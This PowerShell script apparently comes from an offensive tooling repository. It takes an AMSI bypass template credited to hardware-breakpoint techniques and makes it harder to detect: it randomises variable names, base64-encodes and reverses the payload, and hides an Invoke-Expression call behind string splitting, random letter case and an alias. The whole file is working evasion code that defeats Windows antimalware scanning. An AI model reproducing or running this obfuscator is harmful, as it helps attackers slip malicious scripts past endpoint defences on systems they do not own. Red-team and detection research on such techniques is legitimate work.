# Define the path to bypass_obfuscation_template.txt
$templatePath = ".\bypass_obfuscation_template_minified.txt"
#Output Filepath and name
$outfile = ".\obfuscated-bypass-HB.ps1"
#Change if the script to obfuscate has over 1000 lines of Code
$len = 1000


Function Get-Randomtext
{
    param([int]$PasswordLength = 10)
 
    $CharacterSet = @{
            Lowercase   = (97..122) | Get-Random -Count 10 | % {[char]$_}
            Uppercase   = (65..90)  | Get-Random -Count 10 | % {[char]$_}
            Numeric     = (48..57)  | Get-Random -Count 10 | % {[char]$_}
    }
 
    $StringSet = $CharacterSet.Uppercase + $CharacterSet.Lowercase + $CharacterSet.Numeric
    -join(Get-Random -Count $PasswordLength -InputObject $StringSet)
}


Function Get-RandomChar
{
    param([int]$CharLength = 1)
 
    $CharacterSet = @{
            Lowercase   = (97..122) | Get-Random -Count 10 | % {[char]$_}
            Uppercase   = (65..90)  | Get-Random -Count 10 | % {[char]$_}
    }
 
    $StringSet = $CharacterSet.Uppercase + $CharacterSet.Lowercase
    -join(Get-Random -Count $CharLength -InputObject $StringSet)
}

# Perform replacements
$lines = Get-Content $templatePath


for($i=0;$i-lt$len;$i++){
    $varname = "template_var_name_$i"
    $newvarname = Get-Randomtext -PasswordLength (Get-Random -Minimum 7 -Maximum 20)
    $randomChar = Get-RandomChar
    $pattern = "\btemplate_var_name_$i\b"
    $newvarname = $randomChar+$newvarname
    $lines = $lines -replace $pattern, $newvarname;
    sleep 0.5
}

$tempoutfile = Get-Randomtext
$tempfilepath = ".\"+ $tempoutfile +".txt"

$fileContent = $lines;
$fileContent | Set-Content $tempfilepath;

$content = Get-Content -raw $tempfilepath;

$obfuscatedName0 = Get-Randomtext -PasswordLength (Get-Random -Minimum 3 -Maximum 20);
sleep 0.5
$obfuscatedName1 = Get-Randomtext -PasswordLength (Get-Random -Minimum 3 -Maximum 20);
sleep 0.5
$obfuscatedName2 = Get-Randomtext -PasswordLength (Get-Random -Minimum 3 -Maximum 20);
sleep 0.5
$obfuscatedName3 = Get-Randomtext -PasswordLength (Get-Random -Minimum 3 -Maximum 20);
sleep 0.5
$obfuscatedName4 = Get-Randomtext -PasswordLength (Get-Random -Minimum 3 -Maximum 20);
sleep 0.5

$enc = [system.Text.Encoding]::ASCII
$base64 = [Convert]::ToBase64String($enc.GetBytes($content) )
$base64 = $b64 = "`"$base64`""
$base64rev = $b64.ToCharArray() ; [array]::Reverse($base64rev) ; $best64 = -join $base64rev 
$content =  '$'+$obfuscatedName0+' = '+ "$best64 ;"
$content = $content +'$'+$obfuscatedName1+' = $'+$obfuscatedName0+'.ToCharArray() ; [array]::Reverse($'+$obfuscatedName1+') ; $'+$obfuscatedName0+' -join $'+$obfuscatedName1+' 2>&1> $null ;'
$RandomCode = '$'+$obfuscatedName2+' = [System.Text.Encoding]::UTF8.GetString([System.Convert]::FromBase64String("$'+$obfuscatedName1+'")) ;'
$RandomCode = ($RandomCode -split "" | %{if(@(0..1) | Get-Random){$_.toUpper()}else{$_.toLower()}}) -join "" 
$RandomIEX = (("iN"+"voK"+"e"+"-"+"eXP"+"re"+"sSi"+"oN" -split "(.{$(Get-Random(1..3))})" -ne "" | % { '"' + $_ + '"' + "+" }) -join "").toString().trimend("+")
$RandomCode = '$'+$obfuscatedName3+' = ' + $RandomIEX + ' ; New-Alias -name '+$obfuscatedName4+' -Value $'+$obfuscatedName3+' -Force ;'  + $RandomCode +' '+$obfuscatedName4+' $'+$obfuscatedName2+' ;'
$RandomCode = ($RandomCode -split "" | %{if(@(0..1) | Get-Random){$_.toUpper()}else{$_.toLower()}}) -join "" ; 
$content = $content + $RandomCode

Write-Host "Obfuscated Fire and Forget Amsi bypasses using" -ForegroundColor Red ;
Write-Host "HardWare Breakpoints by Maximilian Barz (S.1.l.k.y)" -ForegroundColor Red ;
Write-Host "[Obfuscation completed]" -ForegroundColor Green ;

$content | out-file $outfile;
#rm $tempfilepath;
